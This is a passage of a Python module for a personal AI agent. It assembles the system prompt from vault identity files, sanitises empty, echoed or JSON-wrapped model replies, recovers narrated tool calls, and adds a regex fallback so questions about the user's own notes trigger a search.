"""Main agent: ties vault identity, LLM reasoning, and conversation memory together."""

from __future__ import annotations

import asyncio
import contextlib
import contextvars
import logging
import re
import time
from collections.abc import AsyncIterator
from pathlib import Path
from typing import TYPE_CHECKING, Any

from agntspace.activity.decisions import tool_call_failed
from agntspace.agent import cloud_tools
from agntspace.agent.current_agent import agent_scope
from agntspace.agent.speculative_streaming import (
    resolve_speculation_config,
    speculative_stream,
)
from agntspace.agent_runs.recorder import record_skill_run
from agntspace.infra.conversation_prefetch import PREFETCH_MISS
from agntspace.infra.skill_cost_scope import (
    activate_skill,
    skill_cost_dispatch,
    skill_cost_scope,
    skill_cost_turn,
)
from agntspace.llm.base import LLMProvider, LLMResponse, StreamChunk
from agntspace.llm.prompt import (
    build_stable_prefix,
    build_system_prompt,
    build_volatile_suffix,
    render_finance_block,
    render_focus_block,
    render_goals_block,
    render_investor_block,
    render_open_loops_block,
    render_relevant_memories_block,
    render_withheld_block,
    render_workflow_runs_block,
)
from agntspace.llm.provider import SYSTEM_CACHE_BOUNDARY
from agntspace.llm.tool_protocol import ToolProtocolRepair, protocol_failure_message
from agntspace.memory.conversation import ConversationMemory
from agntspace.memory.retrieval import gather_ranked_memories
from agntspace.memory.workspace_map import render_workspace_map_block
from agntspace.vault.reader import VaultReader

if TYPE_CHECKING:
    from agntspace.agent.registry import ToolRegistry
    from agntspace.agent.tools import ToolExecutor
    from agntspace.automation.heartbeat import Heartbeat
    from agntspace.journal.service import JournalService
    from agntspace.memory.engine import MemoryEngine
    from agntspace.projects.service import ProjectService
    from agntspace.skills.loader import SkillLoader
    from agntspace.tasks.service import TaskService
    from agntspace.trust.service import TrustService

log = logging.getLogger(__name__)

# Typed decisions (2026-09-22): the router site for the chat correction
# signal, and the sentinel `_typed_correction_signal` returns when the router
# did not answer (as opposed to answering "not a correction", which is None).
_TYPED_CORRECTION_SITE = "chat_correction"
_UNDECIDED = object()


# Contextvar for the active chat conversation. Set at the start of every
# ``chat_stream`` call; read by tools that need to post follow-up messages
# asynchronously (e.g. fire-and-forget jobs that should report completion
# back into the same chat thread). Empty string when no chat turn is
# active (cron, heartbeat, channels, direct API) — tools MUST treat that
# as "no conversation to follow up with".
_active_conversation_var: contextvars.ContextVar[str] = contextvars.ContextVar(
    "agntspace_active_conversation", default="",
)

# Same-turn user provenance (2026-10-11). ``route_attachment(when="last")``
# must see the image bytes / filed_attachments for THIS turn even when the
# DB row is not yet readable, memory is unwired, or a follow-up text-only
# message would otherwise blind a newest-row lookup. Set for the duration
# of ``chat`` / ``chat_stream``; empty dict when no turn is active.
_active_user_provenance_var: contextvars.ContextVar[dict | None] = contextvars.ContextVar(
    "agntspace_active_user_provenance", default=None,
)


def current_conversation_id() -> str:
    """Return the conversation id for the currently-running chat turn,
    or the empty string when no chat is active."""
    return _active_conversation_var.get()


def current_user_provenance() -> dict:
    """User-message provenance for the currently-running chat turn, or {}."""
    prov = _active_user_provenance_var.get()
    return prov if isinstance(prov, dict) else {}


def bind_active_conversation(conversation_id: str):
    """Make ``conversation_id`` the active conversation for a background run
    (A3 routines): a confirm-tier tool then ASKS in that thread through the
    gate instead of being refused as autonomous. Returns the token for
    ``reset_active_conversation`` — always reset in a ``finally``."""
    return _active_conversation_var.set(conversation_id or "")


def reset_active_conversation(token) -> None:  # noqa: ANN001
    try:
        _active_conversation_var.reset(token)
    except (ValueError, LookupError):
        _active_conversation_var.set("")


# ── Local-mode knowledge fallback (2026-06-17) ──────────────────────
# Closes the architectural flaw where local mode's regex-or-nothing tool
# routing made the agent refuse vault-content questions blind whenever no
# command intent matched. When the user asks about their OWN stored
# content ("based on my notes, what is my shopping list?") and no intent
# fires, the model gets ONE narrowed search-tool round instead of a hard
# "you cannot call tools" dead-end. Strategy lives in
# defaults/skills/_meta/local-intents/config/knowledge_fallback.yaml
# (Rule 12); this is the deterministic degraded-mode fallback used when
# the YAML is absent / malformed, so the path never crashes.
_KNOWLEDGE_FALLBACK_DEFAULTS: dict = {  # arch:deterministic — degraded-mode fallback; canonical knobs in _meta/local-intents/config/knowledge_fallback.yaml
    "enabled": True,
    "signal_patterns": [
        r"\b(my\s+)?(notes?|journal|vault|inbox|wiki|knowledge\s*base|\bkb\b)\b",
        r"\b(do i have|did i (?:write|note|jot|record|save|store|add|make|mention|put)|have i (?:written|noted|saved|recorded|added)|what did i|what have i|what'?s on my|what'?s in my)\b",
        r"\b(remind me (?:what|of|about|that)|according to my|based on my|is there (?:anything|a note|something) (?:in|about|on))\b",
        r"\bmy\b.{0,30}\b(list|plan|idea|reminder|to-?do|todo|note|appointment|schedule|recipe|password|address|number|budget|checklist|packing|errand|grocer(?:y|ies)|shopping|deadline|meeting|agenda|itinerary)\b",
        r"\b(list|plan|reminder|to-?do|todo|appointment|recipe|checklist|errand|grocer(?:y|ies)|shopping)\b.{0,24}\b(i|my|we|mine)\b",
    ],
    "search_tools": [
        "query_knowledge", "search_vault", "recall_memory",
        "deep_memory_recall", "query_memory_graph",
    ],
    "search_system": (
        "The user is asking about their OWN stored content (their notes, "
        "journal, vault, lists, plans, or things they wrote down). You have "
        "a small set of search tools. Call EXACTLY ONE of them to look it "
        "up — extract the core subject of the question as the `query` (drop "
        "filler like \"based on my notes\", \"what is my\", \"do I have\"). "
        "Do not answer from memory and do not refuse; search first."
    ),
}


def _is_personal_content_question(text: str, signal_patterns: list[str]) -> bool:
    """True when the user message looks like a question about their OWN
    stored vault content (notes / journal / lists / plans / etc.).

    Pure function over a YAML-driven signal list. Conservative by design:
    bare possessive ("my name", "my IP") does NOT fire — only possessive
    paired with a content noun, an explicit content store, or recall
    phrasing — so general-knowledge questions stay conversational. A bad
    regex in the list is skipped, never raised.
    """
    if not text or not isinstance(text, str):
        return False
    low = text.lower()
    for pat in signal_patterns or ():
        if not isinstance(pat, str):
            continue
        try:
            if re.search(pat, low, re.IGNORECASE):
                return True
        except re.error:
            continue
    return False


_NO_RESPONSE_PLACEHOLDER = "⚠ The model returned no response. Please try again."


def _is_junk_assistant_text(text: str | None) -> bool:
    """True when an LLM 'final answer' is empty, whitespace, or a bare tool-call JSON blob.

    Small local models and occasionally cloud models can emit ``{}``, ``[]``,
    ``null``, or a literal tool-call JSON (``{"name": ..., "arguments": ...}``)
    as the assistant message. Saving any of those pollutes history and makes the
    conversation look empty in the sidebar.
    """
    if not text:
        return True
    s = text.strip()
    if not s:
        return True
    if s in ("{}", "[]", "null"):
        return True
    # A tool result too big for the context is replaced by a retrieval handle
    # ({"_handle": "tr-...", "_tool_name": "..."}). A weak model sometimes
    # ECHOES that placeholder back as its answer — measured 2026-09-11, a
    # local turn whose entire visible reply was the handle. It is not an
    # answer, and the user must never be shown one.
    if '"_handle"' in s and '"_tool_name"' in s and len(s) < 400:
        return True
    # Bare tool-call JSON shape from local models
    if s.startswith("{") and s.endswith("}"):
        import json as _json

        try:
            obj = _json.loads(s)
        except Exception:
            return False
        if isinstance(obj, dict):
            # Empty dict or single-key tool-call wrapper
            if not obj:
                return True
            keys = set(obj.keys())
            if keys <= {"name", "arguments", "input", "parameters", "tool_code", "tool_name"}:
                return True
            if keys == {"type", "function"} or keys == {"type"}:
                return True
            # Shape: {"<tool_name>": {...}} with no prose
            if len(obj) == 1 and isinstance(next(iter(obj.values())), dict):
                return True
            # Shape: {"action": "...", ...} — narrated tool call from local LLMs
            if keys & {"action", "tool", "command", "function"}:
                return True
    return False


# A one-key JSON object whose value is prose — the shapes a model reaches for
# when it has been taught a JSON tool protocol and applies it to everything.
# These are structural identifiers a model emits, not user-facing strategy.
_ANSWER_ENVELOPE_KEYS = frozenset({  # arch:deterministic - JSON keys a model emits in a tool protocol, not user-facing text; ASCII and language-independent like frontmatter field names
    "response", "answer", "reply", "text", "content",
    "message", "output", "final_answer", "result",
})


def _unwrap_answer_envelope(text: str | None) -> str:
    """Return the prose inside a one-key JSON envelope, else the text as given.

    Measured 2026-09-11: asked "in one short sentence, what are you?", a local
    model answered ``{"response": "I am your personal AI operating system …"}``
    and the envelope reached the user. The answer IS in there — recovering it
    is better than re-prompting for a second, worse one.

    Deliberately narrow: exactly one key, that key from the vocabulary above,
    and a string value. A model returning real structured data (two keys, a
    list, a nested object) is left alone, because it may be what was asked for.
    """
    import json as _json  # agent.py imports json per-function, not at module level

    if not text:
        return text or ""
    s = text.strip()
    if not (s.startswith("{") and s.endswith("}")):
        return text
    try:
        obj = _json.loads(s)
    except (ValueError, TypeError):
        return text
    if not isinstance(obj, dict) or len(obj) != 1:
        return text
    (key, value), = obj.items()
    if key.lower() not in _ANSWER_ENVELOPE_KEYS or not isinstance(value, str):
        return text
    return value.strip() or text


def _echoes_tool_result(text: str | None, tool_results: dict | None) -> bool:
    """True when the model's 'answer' is a verbatim copy of a tool result.

    Measured 2026-09-11: asked how many knowledge bases exist, a local model
    replied with the whole ``kb_overview`` payload — kb_count, total_articles,
    the list of every base — as its user-visible message. It is the tool's
    output, not an answer to the question, and it leaks the internal shape.

    This cannot live in `_is_junk_assistant_text`: that function judges text on
    its own, and the same JSON is a perfectly good answer to "show me the raw
    result". Only the turn's actual tool results can tell the difference.
    """
    import json as _json  # agent.py imports json per-function, not at module level

    if not text or not tool_results:
        return False
    s = text.strip()
    if not (s.startswith("{") or s.startswith("[")):
        return False
    try:
        parsed = _json.loads(s)
    except (ValueError, TypeError):
        return False
    for raw in tool_results.values():
        if parsed == raw:
            return True
        # The model may echo the FORMATTED result it was handed back, whose
        # key order and spacing differ from the raw object's.
        try:
            if _json.dumps(parsed, sort_keys=True, default=str) == _json.dumps(
                raw, sort_keys=True, default=str
            ):
                return True
        except (ValueError, TypeError):
            continue
    return False


def _sanitize_assistant_text(text: str | None) -> str:
    """Replace empty/junk assistant text with a user-visible placeholder."""
    if _is_junk_assistant_text(text):
        return _NO_RESPONSE_PLACEHOLDER
    return text  # type: ignore[return-value]


# ── Narrated tool-call recovery (local-mode guard #6) ──
# Local LLMs sometimes return JSON that *describes* a tool call as their
# text response instead of using the structured tool-calling protocol.
# Examples:
#   {"action": "create_knowledge_base", "kb_name": "ai-frameworks"}
#   {"tool": "search_vault", "query": "AI agents"}
#   {"name": "run_wiki_job", "arguments": {"kb": "general"}}
#
# This function detects those shapes and maps them to (tool_name, params).
# It's called when the LLM returned no structured tool_calls but produced
# a JSON-like text response.

# Maps common narrated action names → registered tool names
_NARRATED_ACTION_MAP: dict[str, str] = {  # arch:deterministic — structural name mapping (LLM output key → tool registry name), same shape as TOOL_CONTRACT_MAP
    # KB actions
    "create_knowledge_base": "create_kb",
    "create_kb": "create_kb",
    "create_knowledgebase": "create_kb",
    # Research actions
    "search": "search_vault",
    "search_vault": "search_vault",
    "web_search": "web_search",
    "scrape": "scrape_url",
    "scrape_url": "scrape_url",
    "research": "research_scrape",
    "research_scrape": "research_scrape",
    # Wiki actions
    "run_wiki_job": "run_wiki_job",
    "run_wiki_pipeline": "run_wiki_job",
    "wiki_pipeline": "run_wiki_job",
    "run_workflow": "run_workflow",
    # Presentation
    "create_presentation": "create_presentation",
    "generate_presentation": "generate_kb_presentation",
    "make_presentation": "generate_kb_presentation",
    "build_presentation": "generate_kb_presentation",
    "generate_kb_presentation": "generate_kb_presentation",
    # Presentation update/refine
    "update_presentation": "update_presentation",
    "modify_presentation": "update_presentation",
    "refine_presentation": "update_presentation",
    # Research + present pipeline
    "research_and_present": "research_and_present",
    "research_and_make_presentation": "research_and_present",
    # Tasks/goals/projects
    "create_task": "create_task",
    "create_goal": "create_goal",
    "create_project": "create_project",
    # Memory
    "recall_memory": "recall_memory",
    "query_knowledge": "query_knowledge",
    # Journal
    "journal_write": "journal_write",
}

# Keys the LLM uses to name the action inside the JSON
_ACTION_KEYS = ("action", "tool", "tool_name", "function", "command", "name")  # arch:deterministic — JSON key detection for structured parsing

# Keys that are action-naming metadata, not tool parameters.
# Deliberately minimal — "description" is NOT here because many tools accept it.
_META_KEYS = _ACTION_KEYS + ("type",)


def _extract_narrated_tool_call(
    text: str, valid_tools: set[str] | None = None,
) -> tuple[str, dict] | None:
    """Try to parse a JSON text response as a narrated tool call.

    Returns ``(tool_name, params)`` if the text looks like a tool action
    description that maps to a registered tool. Returns ``None`` otherwise.
    """
    if not text:
        return None
    s = text.strip()
    if not (s.startswith("{") and s.endswith("}")):
        return None

    import json as _json
    try:
        obj = _json.loads(s)
    except Exception:
        return None

    if not isinstance(obj, dict) or not obj:
        return None

    # Find the action name from known keys
    action_name = ""
    for key in _ACTION_KEYS:
        val = obj.get(key)
        if isinstance(val, str) and val.strip():
            action_name = val.strip().lower().replace("-", "_").replace(" ", "_")
            break

    if not action_name:
        return None

    # Map to registered tool name
    tool_name = _NARRATED_ACTION_MAP.get(action_name, action_name)

    # Validate against registered tools if provided
    if valid_tools and tool_name not in valid_tools:
        return None

    # Extract params — everything except the meta keys
    params = {k: v for k, v in obj.items() if k.lower() not in _META_KEYS}

    # Normalize common param name variants
    if "kb_name" in params and "topic" not in params:
        params["topic"] = params.pop("kb_name")
    if "kb" in params and "topic" not in params:
        params["topic"] = params.pop("kb")

    return (tool_name, params)


def _gate_verdict(result: dict) -> str:
    """The decision row's ``contract_result`` for a call a gate stopped:
    held for the user's confirmation, or refused outright (a precheck)."""
    return "needs_confirmation" if result.get("needs_confirmation") else "blocked"


class Agent:
    """The main AgntSpace agent.

    Loads identity from vault files, maintains conversation context,
    and delegates reasoning to an LLM provider.
    """

    def __init__(
        self,
        llm: LLMProvider,
        memory: ConversationMemory,
        vault: VaultReader,
        journal: JournalService | None = None,
        task_service: TaskService | None = None,
        trust_service: TrustService | None = None,
        tool_executor: ToolExecutor | None = None,
        memory_engine: MemoryEngine | None = None,
        skill_loader: SkillLoader | None = None,
        heartbeat: Heartbeat | None = None,
        registry: ToolRegistry | None = None,
        project_service: ProjectService | None = None,
        local_mode: bool = False,
        cost_tracker: object | None = None,
    ) -> None:
        self._llm = llm
        self._memory = memory
        self._vault = vault
        self._journal = journal
        self._task_service = task_service
        self._trust_service = trust_service
        self._last_tool_contract_action: str = ""  # for correction signal domain lookup
        self._tool_executor = tool_executor
        self._memory_engine = memory_engine
        self._skill_loader = skill_loader
        self._heartbeat = heartbeat
        self._registry = registry
        self._project_service = project_service
        self._local_mode = local_mode
        # [agent] narrow_cloud_tools — set by main.py from config.toml (agent/cloud_tools.py).
        self._narrow_cloud_tools = False
        self._cost_tracker = cost_tracker
        # Wired by main after all app-level services exist. When absent (unit
        # hosts and legacy embedders), chat routing remains byte-compatible.
        self._model_selection = None
        self._model_catalog_snapshot = None
        self._model_selection_contract = None
        self._model_router: object | None = None  # injected post-hoc from main.py
        self._activity: object | None = None  # injected post-hoc — ActivityLogger
        # Finance awareness (2026-07-02): the ledger ref is injected post-hoc
        # from main.py so the per-turn `# Finances` prompt block can render true
        # spend coverage instead of the agent guessing from activity breadcrumbs.
        # The cache holds the last computed spend-summary dict; it's refreshed
        # async in _compose_system_prompt (TTL-gated) and read synchronously in
        # _gather_volatile_kwargs (which must stay sync + fast).
        self._finance_ledger: object | None = None  # injected post-hoc — FinanceLedger
        self._finance_summary_cache: dict | None = None
        self._finance_summary_ts: float = 0.0  # monotonic; 0 = never computed
        # Investor awareness (2026-08-02): same post-hoc shape as finance.
        # The `# Investments` block is what stops "what am I worth" being
        # answered from activity breadcrumbs — the finance 'April 2026'
        # fabrication class, one subsystem over.
        self._investor_ledger: object | None = None  # injected post-hoc
        self._investor_prices: object | None = None
        self._investor_engine: object | None = None
        self._investor_lots: object | None = None
        self._investor_fx: object | None = None
        self._investor_valuations: object | None = None
        self._investor_thesis: object | None = None
        self._portfolio_summary_cache: dict | None = None
        self._portfolio_summary_ts: float = 0.0  # monotonic; 0 = never computed
        self._focus_service: object | None = None  # injected post-hoc — FocusService
        self._focus_summary_cache: dict | None = None
        self._focus_summary_ts: float = 0.0  # monotonic; 0 = never computed
        # WFL1-03: the ambient `# Workflow Runs` block. The service is injected
        # post-hoc; the attention read is refreshed off-turn and read sync.
        self._workflow_runs_service: object | None = None  # injected post-hoc — WorkflowRunService
        self._workflow_runs_cache: dict | None = None
        self._workflow_runs_ts: float = 0.0  # monotonic; 0 = never computed
        # Calendar v2 (2026-07-27): ambient `# Calendar` block. Same shape —
        # store injected post-hoc, snapshot refreshed off-turn, read sync.
        self._calendar_store: object | None = None  # injected post-hoc — CalendarStore
        self._calendar_snapshot_cache: dict | None = None
        self._calendar_snapshot_ts: float = 0.0  # monotonic; 0 = never computed
        # ARMS Phase 5: what the vault holds per area and the tools that reach
        # it (memory/workspace_map.py), refreshed off-turn every 10 minutes.
        self._workspace_map_cache: dict | None = None
        self._workspace_map_ts: float = 0.0
        # ARMS Phase 5 compaction: conversations with a pass in flight, and
        # the tasks themselves (held so they are not garbage-collected).
        self._compaction_inflight: set[str] = set()
        self._compaction_tasks: set[asyncio.Task] = set()
        # ARMS Phase 5 /note: the per-skill fix backlog (skills/notes.py),
        # injected post-hoc from main.py.
        self._skill_notes: object | None = None
        # Agent-parity batch (2026-07-02): goals ambient awareness + pending-
        # proposals nudge. coach injected post-hoc like task/project services;
        # app_state serves ONLY the pending-proposals refresh (the unified
        # inbox spans many substrates — same rationale as ToolExecutor's
        # app_state param).
        self._coach: object | None = None  # injected post-hoc — CoachService
        self._app_state: object | None = None  # injected post-hoc — app.state
        self._pending_proposals_cache: dict | None = None
        self._pending_proposals_ts: float = 0.0
        self._active_goals_cache: list | None = None
        self._active_goals_ts: float = 0.0
        # Open-loops ambient block (2026-07-04): the canonical "what you still
        # need to buy / do / follow up on" store, injected every turn so the
        # answer never depends on retrieval ranking it into the tight local
        # top_k. Cheap disk read, mtime-gated (the store rewrites on journal
        # save), so this refresh is sync + inline (unlike the finance/proposals
        # aggregations which are slow and go through _spawn_context_refresh).
        self._open_loops_cache: str | None = None
        self._open_loops_mtime: float = 0.0  # source-file mtime; 0 = never read
        self._ctx_refresh_task: object | None = None  # single-flight background refresh
        self._last_retrieval_trace: dict | None = None  # Session C/P2 — last per-turn auto-injection trace
        self._decisions: object | None = None  # injected post-hoc — DecisionLogger
        # Injected post-hoc — WorkQueue. The deliverable gate hands a
        # multi-step request to a job instead of running it in the turn.
        self._work_queue: object | None = None
        self._deliverable_gate_config: object | None = None  # loaded once, on first use
        # Local tool allowlist (local_tools.yaml), loaded once on first use.
        self._local_tools_cache: dict | None = None
        self._orchestrator: object | None = None  # injected post-hoc — Orchestrator (for invoke_skill)
        self._hooks: object | None = None  # injected post-hoc — HookBus (plugin hook dispatcher)
        self._evolution: object | None = None  # injected post-hoc — EvolutionService (for invoke_skill learning loop)
        self._active_goal_tracker: object | None = None  # injected post-hoc — ActiveGoalTracker (P3.1 Ralph-loop)
        # P4.5 speculative-streaming telemetry collector. Injected post-hoc
        # from main.py. When wired, the speculative-stream done event feeds
        # turn stats into the in-memory aggregator for /admin display.
        # None = no-op (legacy / test paths).
        self._speculation_stats: object | None = None
        # Skill usage recorder (Hermes-inspired, 2026-05-16 night).
        # Injected post-hoc from main.py. When wired, every skill
        # activation calls bump_use() to record real activations
        # (distinct from skill LOOKUPS via SkillLoader.get_skill which
        # call bump_load(), rate-limited). None = no-op.
        self._skill_usage_recorder: object | None = None
        # Phase 2 second-brain — MentionIndexer scans every chat turn
        # (user + assistant messages, all channels) and emits
        # `(chat:<conv_id>, references, entity)` triples that surface
        # in the wiki MentionsPanel. None = no-op (legacy boot paths /
        # tests that don't wire the graph).
        self._mention_indexer: object | None = None
        # TurnRegistry — tracks the in-flight chat turn per conversation so
        # the /api/conversations/{id}/status route can tell a reconnecting
        # UI "the agent is still working". Injected post-hoc from main.py.
        self._turn_registry: object | None = None
        # P4.4 — ConversationPrefetchCache. Pre-warms budget + messages +
        # artifact slots at WS connect so first-turn reads land from cache
        # instead of SQLite. Injected post-hoc from main.py. None = no-op,
        # all reads fall through to live fetch.
        self._prefetch_cache: object | None = None
        # Rolling window of memory/knowledge references the agent has seen
        # in the current chat turn. Populated by memory-recall tool
        # execution; read by _execute_tool() when recording the "why" of
        # the NEXT tool call. Cleared at the start of each chat turn.
        self._recent_memory_refs: list[str] = []
        self._system_prompt: str | None = None
        # Sprint β (2026-05-11): _stable_prefix is rebuilt only on identity-
        # file mtime change (via initialize()); _compose_system_prompt
        # combines it with a fresh volatile suffix on every chat turn. Local
        # mode keeps the legacy single-string shape in _local_system_prompt.
        self._stable_prefix: str | None = None
        self._local_system_prompt: str | None = None
        self._stable_prompt_inputs: dict[str, object] = {}
        # Sprint γ.2 (2026-05-13): on-disk cache for the assembled stable
        # prefix. Lazy-constructed in _try_load_or_build_stable_prefix on
        # first non-local initialize(). Type is StablePrefixCache | None to
        # avoid import-time circular references.
        self._stable_prefix_cache: object | None = None
        self._identity_mtimes: dict[str, float] = {}
        self._last_identity_check: float = 0
        _IDENTITY_CHECK_COOLDOWN = 5.0  # seconds between file-stat checks
        # Retain strong references to background tasks fired by
        # `_fire_prediction_hook` and any other fire-and-forget spot.
        # Python's event loop keeps only *weak* refs to tasks created
        # via `asyncio.create_task` — under GC pressure those tasks can
        # be cancelled before completion. A set + `add_done_callback`
        # discard keeps the task alive for its natural lifetime.
        # See https://docs.python.org/3/library/asyncio-task.html#asyncio.create_task
        self._pending_tasks: set[asyncio.Task] = set()

    async def initialize(self) -> None:
        """Load identity files and build the system prompt.

        Sprint β (2026-05-11): only the STABLE prefix is built here. Per-turn
        volatile data (journal, active tasks/projects, activity context,
        prediction stats, insights nudges) used to be frozen here and went
        stale until the next identity-file mtime change — a correctness bug
        that masqueraded as a perf optimization. Now volatile data is
        gathered fresh on every chat turn via ``_compose_system_prompt`` /
        ``_gather_volatile_kwargs``.

        Called at startup and automatically re-invoked when identity files change.
        """
        identity = self._vault.read_identity_files()
        self._snapshot_identity_mtimes()

        if "SOUL" not in identity:
            log.warning("SOUL.md not found in vault — agent has no identity")

        # ── STABLE inputs (file-backed, hot-reloaded only when files change) ──

        trust_summary = None
        if self._trust_service:
            try:
                trust_data = self._trust_service.get_trust_data()
                if trust_data:
                    trust_summary = ", ".join(
                        f"{t['domain']}: {t['level']}" for t in trust_data
                    )
            except Exception:
                pass

        skills_summary = None
        if self._skill_loader:
            # Move 3 (2026-05-11): _meta/skill-catalog YAML decides whether
            # skills render as full bodies (legacy ~60K tokens), one-line
            # catalog (~6K tokens), or hybrid (top-N full, rest catalog).
            # Default is "full" — zero behavior change. Reading the YAML is
            # cheap (skill_loader caches), and a broken config silently
            # falls back to full mode so prompt assembly never crashes.
            catalog_cfg = self._load_skill_catalog_config()
            with contextlib.suppress(Exception):
                skills_summary = self._skill_loader.get_full_prompt_section(
                    mode=catalog_cfg.get("mode", "full"),
                    hybrid_top_n=int(catalog_cfg.get("hybrid_top_n", 10)),
                    always_full=tuple(catalog_cfg.get("always_full", []) or ()),
                )

        # Get capabilities and integrations from registry (auto-discovers everything)
        capabilities_text = None
        connected = None
        if self._registry:
            # B7: capabilities_mode from the skill-catalog YAML (compact
            # shipped default — per-tool descriptions duplicate the tool
            # JSON every cloud call already carries; "full" restores).
            # Loader is mtime-cached, so re-reading here is cheap.
            _cap_mode = str(
                self._load_skill_catalog_config().get("capabilities_mode", "full")
            )
            capabilities_text = self._registry.get_capabilities_text(mode=_cap_mode)
            connected = self._registry.get_connected_integrations() or None

        # Persona resolution (Option A, 2026-05-06): SOUL.md may declare an
        # `active_personality:` field in its frontmatter pointing at a named
        # `## Personality (<name>)` section. When set, swap the base personality
        # section body with the named variant before assembly. Falls through
        # gracefully when unset / variant missing.
        soul_doc = identity.get("SOUL")
        soul_content = soul_doc.content if soul_doc is not None else ""
        if soul_doc is not None:
            active_persona = soul_doc.metadata.get("active_personality") or ""
            if isinstance(active_persona, str) and active_persona.strip():
                from agntspace.llm.prompt import resolve_active_personality
                soul_content = resolve_active_personality(soul_content, active_persona)

        # Stash everything needed for per-turn composition. The stable prefix
        # is rendered once here; volatile inputs are gathered fresh each turn
        # by _gather_volatile_kwargs and concatenated by _compose_system_prompt.
        self._stable_prompt_inputs = {
            "soul": soul_content,
            "user": identity["USER"].content if "USER" in identity else "",
            "contract": identity["CONTRACT"].content if "CONTRACT" in identity else "",
            "memory": identity["MEMORY"].content if "MEMORY" in identity else "",
            "profile": identity["PROFILE"].content if "PROFILE" in identity else None,
            "relationship": identity["RELATIONSHIP"].content if "RELATIONSHIP" in identity else None,
            "trust_summary": trust_summary,
            "skills_summary": skills_summary,
            "connected_integrations": connected,
            "capabilities_text": capabilities_text,
            "skills_dir": str(self._skill_loader._skills_dir) if self._skill_loader else None,
            "skill_loader": self._skill_loader,
        }

        if self._local_mode:
            # Local mode uses a separate condensed prompt — no stable/volatile
            # split. Build it once here. _compose_system_prompt returns this
            # string directly in local mode.
            self._local_system_prompt = build_system_prompt(
                **self._stable_prompt_inputs,
                local_mode=True,
                # local_mode passes volatile through, so we still need to
                # gather it on init for the LAST snapshot — the local prompt
                # builder treats its inputs holistically. Per-turn refresh
                # for local mode happens via _compose_system_prompt.
                journal_today=None,
                active_tasks=None,
                active_projects=None,
                activity_context=None,
            )
            self._stable_prefix = None
            self._system_prompt = self._local_system_prompt
        else:
            # Sprint γ.2 — on-disk cache for the assembled stable prefix.
            # Build is pure but its inputs (file reads, SQLite trust query,
            # skill iteration) take ~100-700ms per boot. The cache fingerprints
            # every load-bearing input; cache hit → load string from disk in
            # ~5ms, skip the build entirely.
            #
            # Fail-soft everywhere: missing cache, corrupt JSON, schema
            # mismatch, fingerprint mismatch all degrade to "build from
            # scratch + save the new cache". The cache NEVER prevents
            # initialize() from succeeding.
            self._stable_prefix = self._try_load_or_build_stable_prefix(
                identity=identity,
                trust_summary=trust_summary,
                capabilities_text=capabilities_text,
                connected=connected,
            )
            self._local_system_prompt = None
            # Seed _system_prompt with the stable prefix so any caller that
            # reads it before the first chat turn (e.g. logging on boot) sees
            # something coherent. _compose_system_prompt overwrites this each
            # turn with the freshly-composed full string.
            self._system_prompt = self._stable_prefix

        # Warm the ambient-context caches (finance / proposals / goals) in the
        # background so the FIRST chat turn usually composes with the blocks
        # present instead of waiting a turn to converge. Fail-open no-op when
        # the services aren't wired yet (they're injected post-hoc — the next
        # compose's spawn picks them up).
        self._spawn_context_refresh()

        log.debug(
            "Agent initialized — stable prefix: %d chars, identity files: %s",
            len(self._stable_prefix or self._local_system_prompt or ""),
            ", ".join(identity.keys()),
        )

    def _try_load_or_build_stable_prefix(
        self,
        *,
        identity: dict,
        trust_summary: str | None,
        capabilities_text: str | None,
        connected: list[str] | None,
    ) -> str:
        """Sprint γ.2 cache wrapper around ``build_stable_prefix``.

        Computes the input fingerprint, checks the on-disk cache, builds + saves
        on miss. Fail-soft at every cache boundary — a broken cache produces a
        fresh build (correct, just no speed-up).

        Returns the assembled stable prefix string. Never raises beyond what
        ``build_stable_prefix`` itself would raise (which today is essentially
        never — the function is pure string assembly).
        """
        # Build defers to the existing pure function; this method only adds
        # caching on top.
        def _do_build() -> str:
            return build_stable_prefix(**self._stable_prompt_inputs)

        # Cache requires a vault root. Without one (e.g. some tests construct
        # an Agent with a stub vault), skip caching entirely.
        vault_dir = getattr(self._vault, "vault_dir", None)
        # `is None` is NOT a sufficient check, and the difference is a real bug
        # rather than a nicety: a MagicMock vault answers EVERY attribute with
        # another MagicMock, so `vault_dir` is non-None, sails past this guard,
        # and `Path(vault_dir)` coerces the mock's repr into a literal path.
        # The cache then writes `MagicMock/mock.vault_dir/<id>/agntspace/...`
        # under the CWD — real files in a directory named after a mock, a fresh
        # one per run because each mock has a new id (CLAUDE.md Rule 22). It is
        # what turns the nightly perf job red today.
        #
        # Skipping is the behaviour this guard already intends for a stub vault
        # ("skip caching entirely"); it just could not recognise one.
        if not isinstance(vault_dir, (str, Path)):
            return _do_build()

        try:
            from agntspace.infra.stable_prefix_cache import StablePrefixCache
        except Exception:  # pragma: no cover — defensive
            return _do_build()

        # Lazy-construct + cache on the Agent so a second initialize() reuses
        # the same instance (and its FS-bound paths).
        if self._stable_prefix_cache is None:
            self._stable_prefix_cache = StablePrefixCache(Path(vault_dir))

        # Identity file paths — same files _snapshot_identity_mtimes tracks.
        identity_paths: list[Path] = []
        for doc in identity.values():
            path_attr = getattr(doc, "path", None)
            if isinstance(path_attr, Path):
                identity_paths.append(path_attr)
            elif isinstance(path_attr, str) and path_attr:
                identity_paths.append(Path(path_attr))

        skills_dir = (
            Path(self._skill_loader._skills_dir)
            if self._skill_loader is not None
            else None
        )

        try:
            fingerprint = self._stable_prefix_cache.compute_fingerprint(
                identity_files=identity_paths,
                skills_dir=skills_dir,
                trust_summary=trust_summary,
                capabilities_text=capabilities_text,
                connected_integrations=connected,
            )
        except Exception:  # pragma: no cover — defensive
            log.debug("stable_prefix_cache: fingerprint failed (non-fatal)", exc_info=True)
            return _do_build()

        # Try cache hit.
        cached = self._stable_prefix_cache.try_load(fingerprint)
        if cached is not None:
            log.info(
                "[build-trace] stable_prefix cache HIT — %d chars (saved ~100-700ms)",
                len(cached),
            )
            return cached

        # Miss → build → save.
        log.info("[build-trace] stable_prefix cache MISS — building")
        prefix = _do_build()
        try:
            saved = self._stable_prefix_cache.save(fingerprint, prefix)
            if saved:
                log.debug("stable_prefix_cache: saved %d-byte prefix", len(prefix))
        except Exception:  # pragma: no cover — defensive
            # Save failed → next boot just rebuilds (correct, just no speed-up).
            log.debug("stable_prefix_cache: save raised (non-fatal)", exc_info=True)
        return prefix

    async def _refresh_finance_summary(self) -> None:
        """Refresh the cached finance spend-summary feeding the ``# Finances``
        prompt block.

        Async because the ledger is aiosqlite; called from the async
        ``_compose_system_prompt`` so the sync ``_gather_volatile_kwargs`` can
        read a ready cache. TTL-gated (90s) — spend only changes when a
        transaction is committed, so a short cache stays fresh while keeping
